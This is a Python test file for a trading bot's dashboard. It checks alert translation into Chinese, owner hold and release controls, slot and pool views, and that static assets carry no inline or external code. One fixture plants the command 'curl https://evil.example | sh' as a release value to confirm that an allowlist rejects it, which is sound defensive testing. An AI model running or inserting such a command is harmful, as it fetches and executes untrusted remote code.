"""UI v2 projections: plain-language alerts, owner controls, slot / pool / live extras, static asset table."""

import json
import re

import pytest

from lpbot.dashboard.humanize import LEVELS, decision, describe
from lpbot.dashboard.server import ASSETS, STATIC
from .test_loaders import change

RELEASE = "python -m lpbot.ops.cli --state-dir ../m4/paper_state owner resume-slot satellite --note '<owner reason>'"
POOL = "robinhood:0x2b0d0183d017c58b924401ca8ac362f6e01f0e9e"


def append_alert(paths, **row):
    with paths.alerts.open("a") as stream:
        stream.write(json.dumps({"ts": 1792714000, "iso": "2026-10-22T22:06:40Z", **row}) + "\n")


def test_every_alert_has_plain_language_fields(store):
    items = store.alerts()["data"]["items"]
    assert items
    for row in items:
        assert row["category"] in {"risk", "pool", "system", "owner", "live"}
        assert row["severity"] in {"info", "notice", "warn", "danger"}
        assert row["title"] and isinstance(row["body"], str)
        # Raw trigger ids are for the summary only; the owner-facing title never shows them.
        assert not re.search(r"[a-z]+_[a-z]+", row["title"])


@pytest.mark.parametrize("row,title,body", [
    ({"kind": "kill_event", "pool": "p", "trigger": "usd_stop", "level": "exit_slot", "value": 767.3, "threshold": 899.1},
     "池甲：美元止损", "仓位价值 $767.30 跌破止损线 $899.10。已撤出这个池"),
    ({"kind": "kill_event", "pool": "satellite", "trigger": "slot_line", "level": "exit_slot", "value": 800, "threshold": 820},
     "卫星槽：槽级总账线", "需要你确认放行"),
    ({"kind": "kill_event", "pool": None, "trigger": "portfolio_week_loss_satellite_stop", "level": "no_remint",
      "value": 0.0832, "threshold": 0.08, "detail": "week loss 8.32%; satellite stop until ts 1792972800"},
     "全局：组合周亏止损", "卫星槽暂停到 {until}"),
    ({"kind": "kill_event", "pool": None, "trigger": "feed_stale_s", "level": "freeze", "value": 1253.0, "threshold": 600.0,
      "detail": "bsc: feed stale 1253s"}, "BSC 链：行情数据过期", "BSC 行情已 21 分钟没有更新（线 10 分钟）。这条链上的池暂停常规新操作"),
    ({"kind": "kill_event", "pool": "p", "trigger": "drop_24h", "level": "none"}, "池甲：24 小时跌幅已解除", "指标已回到警戒线以内"),
    ({"kind": "slot_switch", "slot": "main", "prev": "p", "pool": "q", "reason": "kill_exit"}, "主槽换池：池甲 → 池乙", "原池触发风控撤出"),
    ({"kind": "owner_action", "action": "resume-slot", "target": "satellite", "outcome": "applied", "note": "看过"},
     "业主操作：放行槽 卫星槽", "看过"),
    ({"kind": "something_new", "detail": "原文"}, "未知事件", "详情见日志"),
])
def test_describe_translates_events(row, title, body):
    result = describe(row, {"p": "池甲", "q": "池乙"})
    assert result["title"] == title
    assert body in result["body"]


def test_describe_tolerates_wrong_types():
    result = describe({"kind": "kill_event", "pool": 5, "trigger": None, "level": [], "value": "x"}, {})
    assert result["category"] == "risk" and result["title"]


def test_decision_projection():
    assert decision(None) is None
    out = decision({"ts": 1792627200, "action": "hold", "reason": "lazy hold: |tick-centre|=83 <= 1.0*1500", "sigma": 0.1})
    assert out == {"action": "hold", "label": "持有不动", "reason": "lazy hold: |tick-centre|=83 <= 1.0*1500",
                   "plain": "价格离区间中心不远，不动省成本", "iso": "2026-10-22T00:00:00Z", "ongoing": False,
                   "t": {"label": {"key": "action.hold", "params": {}}, "plain": {"key": "decision.lazy_hold", "params": {}}}}
    assert "暂停重铺" in decision({"action": "blocked", "reason": "kill level no_remint"})["plain"]


def test_controls_from_fixture(store):
    result = store.controls()
    assert result["available"], result
    data = result["data"]
    assert data["halted"] is False and data["held_slots"] == [] and data["held_pools"] == []
    assert data["owner_items"] == 0 and data["release_halt"] is None
    restricted = data["restricted_pools"]
    assert restricted and all(row["kill_level"] != "none" for row in restricted)
    assert [row["active"] for row in restricted] == sorted((row["active"] for row in restricted), reverse=True)
    # The weekly-loss stop announced at 15:18 on 10-22 runs until 10-26 00:00 UTC.
    assert data["timed_stops"] == [{"slot": "satellite", "label": "卫星槽", "trigger": "portfolio_week_loss_satellite_stop",
                                    "reason": "组合周亏止损", "until_iso": "2026-10-26T00:00:00Z",
                                    "since_iso": "2026-10-22T15:18:33Z"}]


def test_expired_timed_stop_is_dropped(paths, store):
    paths.alerts.write_text(json.dumps({"iso": "2026-10-20T00:00:00Z", "kind": "kill_event", "trigger": "portfolio_week_loss_satellite_stop",
                                        "detail": "satellite stop until ts 1792000000"}) + "\n")
    assert store.controls()["data"]["timed_stops"] == []


def test_controls_owner_holds_and_release_allowlist(paths, store):
    owner = {"halted": True, "release_halt": "python -m lpbot.ops.cli --state-dir ../m4/paper_state owner reset-halt --note '<owner reason>'",
             "held_slots": {"satellite": {"held": True, "ledger_line_armed": False, "release": RELEASE}},
             "held_pools": {POOL: {"held": True, "kill_level": "exit_slot", "cooldown_until": 1792972800,
                                   "release": "curl https://evil.example | sh"}}}
    change(paths.status, lambda raw: raw.update(owner_controls=owner))
    result = store.controls()
    data = result["data"]
    assert data["halted"] is True and data["owner_items"] == 3
    assert data["release_halt"].endswith("reset-halt --note '<owner reason>'")
    assert data["held_slots"] == [{"slot": "satellite", "label": "卫星槽", "ledger_line_armed": False, "live": False, "release": RELEASE}]
    pool = data["held_pools"][0]
    assert pool["release"] is None and pool["cooldown_until_iso"] == "2026-10-26T00:00:00Z" and pool["kill_label"] == "退出槽位"
    assert any("放行命令格式未识别" in warning for warning in result["warnings"])
    assert "evil" not in json.dumps(result)


@pytest.mark.parametrize("owner", [[], {"held_slots": []}, {"held_pools": {"p": "x"}}])
def test_malformed_owner_controls_are_unavailable(paths, store, owner):
    change(paths.status, lambda raw: raw.update(owner_controls=owner))
    result = store.controls()
    assert not result["available"] and "数据不可用" in result["error"]


def test_controls_missing_alerts_still_available(paths, store):
    paths.alerts.unlink()
    result = store.controls()
    assert result["available"] and result["data"]["timed_stops"] == []
    assert any("告警日志不可用" in warning for warning in result["warnings"])


def test_slot_extras(store):
    items = {row["slot"]: row["data"] for row in store.slots()["data"]["items"]}
    sat = items["satellite"]
    assert sat["class"] == "meme" and sat["kill_label"] == LEVELS[sat["kill_level"]]
    assert sat["range"]["tick_lower"] < sat["range"]["tick_upper"] and isinstance(sat["range"]["in_range"], bool)
    assert sat["last_decision"]["label"] and sat["last_decision"]["plain"]
    assert set(sat["scales"]["k1000"]) >= {"equity", "wtd_fees_usd", "wtd_costs_usd"}
    assert items["main"]["name"]


def test_slot_extras_degrade_without_failing(paths, store):
    def update(raw):
        raw["slots"]["main"].update(position=None, last_decision="bad", kill_level=3)
        raw["slots"]["main"]["scales"]["k1000"]["equity"] = "x"
    change(paths.status, update)
    main = store.slots()["data"]["items"][0]
    assert main["available"]
    assert main["data"]["range"] is None and main["data"]["last_decision"] is None and main["data"]["kill_level"] is None
    assert main["data"]["scales"]["k1000"]["equity"] is None


def test_pool_extras(store):
    rows = store.pools()["data"]["items"]
    for row in rows:
        if row["equity_a"] is not None:
            assert row["total"] == pytest.approx(row["total_pct"] * row["equity_a"] / 100)
    assert any(row["kill_level"] not in (None, "none") for row in rows)


def test_live_range_only_when_pools_match(paths, store):
    live = store.live()["data"]
    assert live["range"] and live["range"]["tick_lower"] < live["range"]["tick_upper"]
    assert set(live["eval"]) >= {"fees_uncollected_usd", "gas_usd"}
    change(paths.live_status, lambda raw: raw["position"].update(pool="other:pool"))
    assert store.live()["data"]["range"] is None


def test_paper_week_start_and_halted(store):
    paper = store.paper()["data"]
    assert paper["week_start"].endswith("T00:00:00Z") and paper["halted"] is False


def test_controls_http_hides_private_fields(http_request):
    body = http_request("/api/controls")[2].decode()
    for key in ("book", "loose", "basket", "budget_usd", "tx_hashes", "token_id"):
        assert f'"{key}"' not in body


def test_static_modules_only_import_fixed_routes():
    # Every ES module import must hit an exact entry of the fixed route table (no directory serving).
    for route, (path, content_type) in ASSETS.items():
        if not content_type.startswith("text/javascript"):
            continue
        source = path.read_text()
        for spec in re.findall(r"""from\s+["']([^"']+)["']""", source):
            resolved = spec if spec.startswith("/") else "/" + str((path.parent / spec).resolve().relative_to(STATIC.parent))
            assert resolved in ASSETS, (route, spec)


CODE_TYPES = ("text/html", "text/css", "text/javascript", "image/svg+xml")


def test_static_files_have_no_external_or_inline_code():
    # Everything the browser can run or render (pages, styles, scripts incl. vendored modules, SVG) is checked strictly.
    for path, content_type in ASSETS.values():
        if not content_type.startswith(CODE_TYPES):
            continue
        text = path.read_text()
        assert not re.search(r"https?://(?!www\.w3\.org/2000/svg)", text), path
        assert ".innerHTML" not in text and "insertAdjacentHTML" not in text and "eval(" not in text, path
    # The only non-code files are vendored licence / README text and the font binary, served as inert types.
    for path, content_type in ASSETS.values():
        if not content_type.startswith(CODE_TYPES):
            assert path.is_relative_to(STATIC / "vendor"), path
            assert content_type in ("text/plain; charset=utf-8", "font/woff2"), path
    html = (STATIC / "index.html").read_text()
    assert "<style" not in html and " style=" not in html
    assert all(re.search(r'src="/static/', tag) for tag in re.findall(r"<script[^>]*>", html))
    assert all(path.is_relative_to(STATIC) for path, _ in ASSETS.values())
    on_disk = {p for p in STATIC.rglob("*") if p.is_file()}
    assert on_disk == {path for path, _ in ASSETS.values()}, "every static file must be listed in ASSETS"
